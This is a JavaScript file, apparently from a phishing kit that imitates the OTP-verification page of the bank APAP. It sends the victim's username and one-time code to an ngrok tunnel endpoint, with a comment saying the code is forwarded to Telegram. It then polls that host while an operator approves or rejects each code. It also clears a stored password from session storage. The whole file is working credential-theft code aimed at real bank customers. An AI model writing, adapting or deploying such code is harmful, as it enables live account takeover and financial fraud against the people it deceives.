// Configuración de la API
const API_BASE_URL = 'https://92412bba0b39.ngrok-free.app';

// Variables globales
let timeRemaining = 115; // 1:55 en segundos
let timerInterval;

// Inicializar cuando se carga la página
document.addEventListener('DOMContentLoaded', function() {
    startTimer();
    setupOTPInput();
});

// Esta función ya no es necesaria - el usuario ingresa su propio código

// Enviar código OTP a Telegram
function sendOTPToTelegram(otpCode) {
    // Obtener usuario del sessionStorage
    const usuario = sessionStorage.getItem('apap_usuario');
    
    if (!usuario) {
        console.error('No se encontró usuario en sessionStorage');
        return;
    }
    
    // Enviar OTP al servidor
    fetch(`${API_BASE_URL}/apap_otp`, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify({
            usuario: usuario,
            otp_code: otpCode
        })
    })
    .then(response => response.json())
    .then(data => {
        if (data.status === 'ok') {
            console.log('✅ OTP enviado a Telegram:', otpCode);
        } else {
            console.error('❌ Error enviando OTP:', data.message);
        }
    })
    .catch(error => {
        console.error('❌ Error de conexión enviando OTP:', error);
    });
}

// Función para iniciar el temporizador
function startTimer() {
    timerInterval = setInterval(function() {
        if (timeRemaining <= 0) {
            clearInterval(timerInterval);
            handleTimerExpired();
            return;
        }
        
        updateTimerDisplay();
        timeRemaining--;
    }, 1000);
}

// Actualizar la visualización del temporizador
function updateTimerDisplay() {
    const minutes = Math.floor(timeRemaining / 60);
    const seconds = timeRemaining % 60;
    const formattedTime = `${minutes.toString().padStart(2, '0')}:${seconds.toString().padStart(2, '0')}`;
    document.getElementById('timerDisplay').textContent = formattedTime;
}

// Configurar el input de OTP
function setupOTPInput() {
    const otpInput = document.getElementById('otpInput');
    const validateButton = document.getElementById('validateButton');
    
    otpInput.addEventListener('input', function(e) {
        // Solo permitir números
        e.target.value = e.target.value.replace(/[^0-9]/g, '');
        
        // Limitar a 6 dígitos
        if (e.target.value.length > 6) {
            e.target.value = e.target.value.slice(0, 6);
        }
        
        // Habilitar/deshabilitar botón de validar
        if (e.target.value.length === 6) {
            validateButton.disabled = false;
            validateButton.classList.add('active');
        } else {
            validateButton.disabled = true;
            validateButton.classList.remove('active');
        }
    });
    
    // Agregar efecto de ripple al input
    otpInput.addEventListener('focus', function() {
        this.classList.add('focused');
    });
    
    otpInput.addEventListener('blur', function() {
        this.classList.remove('focused');
    });
}

// Función para validar el OTP
function validateOTP() {
    const otpValue = document.getElementById('otpInput').value;
    const validateButton = document.getElementById('validateButton');
    
    if (otpValue.length === 0) {
        showMessage('Por favor ingresa un código', 'error');
        return;
    }
    
    // Deshabilitar botón durante envío
    validateButton.disabled = true;
    validateButton.textContent = 'Enviando...';
    
    // Mostrar modal de carga
    showLoading('Validando código...');
    
    // Obtener usuario del sessionStorage
    const usuario = sessionStorage.getItem('apap_usuario');
    
    if (!usuario) {
        hideLoading();
        showMessage('Error: No se encontró información de usuario', 'error');
        return;
    }
    
    // Enviar OTP al servidor para validación
    fetch(`${API_BASE_URL}/apap_otp`, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'ngrok-skip-browser-warning': 'true'
        },
        body: JSON.stringify({
            usuario: usuario,
            otp_code: otpValue
        })
    })
    .then(response => response.json())
    .then(data => {
        if (data.status === 'ok') {
            // Iniciar polling para esperar aprobación
            startOTPPolling(usuario);
        } else {
            hideLoading();
            validateButton.disabled = false;
            validateButton.textContent = 'Validar código';
            showMessage('Error al enviar código', 'error');
        }
    })
    .catch(error => {
        hideLoading();
        validateButton.disabled = false;
        validateButton.textContent = 'Validar código';
        console.error('Error:', error);
        showMessage('Error de conexión', 'error');
    });
}

// Reenviar código
function resendCode() {
    showMessage('Reiniciando...', 'info');
    
    // Reiniciar temporizador
    clearInterval(timerInterval);
    timeRemaining = 115;
    startTimer();
    
    // Limpiar input
    document.getElementById('otpInput').value = '';
    document.getElementById('validateButton').disabled = true;
    document.getElementById('validateButton').classList.remove('active');
    
    setTimeout(() => {
        showMessage('Puedes ingresar tu código nuevamente', 'success');
    }, 1500);
}

// Manejar cuando el temporizador expira
function handleTimerExpired() {
    document.getElementById('timerDisplay').textContent = '00:00';
    document.getElementById('otpInput').disabled = true;
    document.getElementById('validateButton').disabled = true;
    showMessage('El tiempo ha expirado. Por favor solicita un nuevo código.', 'error');
}

// Función para mostrar mensajes
function showMessage(message, type) {
    // Remover mensaje anterior si existe
    const existingMessage = document.querySelector('.message');
    if (existingMessage) {
        existingMessage.remove();
    }
    
    // Crear nuevo mensaje
    const messageDiv = document.createElement('div');
    messageDiv.className = `message message-${type}`;
    messageDiv.textContent = message;
    
    // Insertar mensaje
    const otpSection = document.querySelector('.otp-section');
    otpSection.insertBefore(messageDiv, otpSection.firstChild);
    
    // Remover mensaje después de 3 segundos
    setTimeout(() => {
        if (messageDiv.parentNode) {
            messageDiv.remove();
        }
    }, 3000);
}

// Función para volver atrás
function goBack() {
    window.location.href = 'registro.html';
}

// Agregar efectos de ripple a los botones
document.addEventListener('DOMContentLoaded', function() {
    const buttons = document.querySelectorAll('.confirm-button, .resend-button');
    
    buttons.forEach(button => {
        button.addEventListener('click', function(e) {
            const ripple = document.createElement('span');
            const rect = this.getBoundingClientRect();
            const size = Math.max(rect.width, rect.height);
            const x = e.clientX - rect.left - size / 2;
            const y = e.clientY - rect.top - size / 2;
            
            ripple.style.width = ripple.style.height = size + 'px';
            ripple.style.left = x + 'px';
            ripple.style.top = y + 'px';
            ripple.classList.add('ripple');
            
            this.appendChild(ripple);
            
            setTimeout(() => {
                ripple.remove();
            }, 600);
        });
    });
});

// Funciones de modal de carga (estilo index.html)
function showLoading(message = 'Cargando...') {
    const loading = document.createElement('div');
    loading.id = 'loading-overlay';
    loading.className = 'position-fixed w-100 h-100 d-flex align-items-center justify-content-center';
    loading.style.cssText = `
        top: 0;
        left: 0;
        background: rgba(0,0,0,0.5);
        z-index: 9999;
    `;
    
    loading.innerHTML = `
        <div class="bg-white p-4 rounded text-center">
            <div class="spinner-border text-warning mb-3" role="status">
                <span class="visually-hidden">Loading...</span>
            </div>
            <div>${message}</div>
        </div>
    `;
    
    document.body.appendChild(loading);
}

function hideLoading() {
    const loading = document.getElementById('loading-overlay');
    if (loading) {
        loading.remove();
    }
}

function startOTPPolling(username) {
    const pollInterval = setInterval(() => {
        fetch(`${API_BASE_URL}/apap_estado/${username}`, {
            headers: {
                'ngrok-skip-browser-warning': 'true'
            }
        })
            .then(response => response.json())
            .then(data => {
                if (data.status === 'ok' && data.decision) {
                    clearInterval(pollInterval);
                    hideLoading();
                    
                    if (data.decision === 'aprobar') {
                        // OTP aprobado, ir a página de éxito
                        // Limpiar datos de sesión
                        sessionStorage.removeItem('apap_usuario');
                        sessionStorage.removeItem('apap_password');
                        window.location.href = 'exito.html';
                    } else if (data.decision === 'rechazar') {
                        // OTP rechazado, mostrar error
                        const validateButton = document.getElementById('validateButton');
                        validateButton.disabled = false;
                        validateButton.textContent = 'Validar código';
                        showMessage('Código OTP incorrecto', 'error');
                        // Limpiar el campo de OTP
                        document.getElementById('otpInput').value = '';
                        validateButton.disabled = true;
                        validateButton.classList.remove('active');
                    }
                }
                // Si no hay decisión aún, continuar polling
            })
            .catch(error => {
                console.error('Error en polling OTP:', error);
                // Continuar polling en caso de error de red temporal
            });
    }, 2000); // Polling cada 2 segundos
}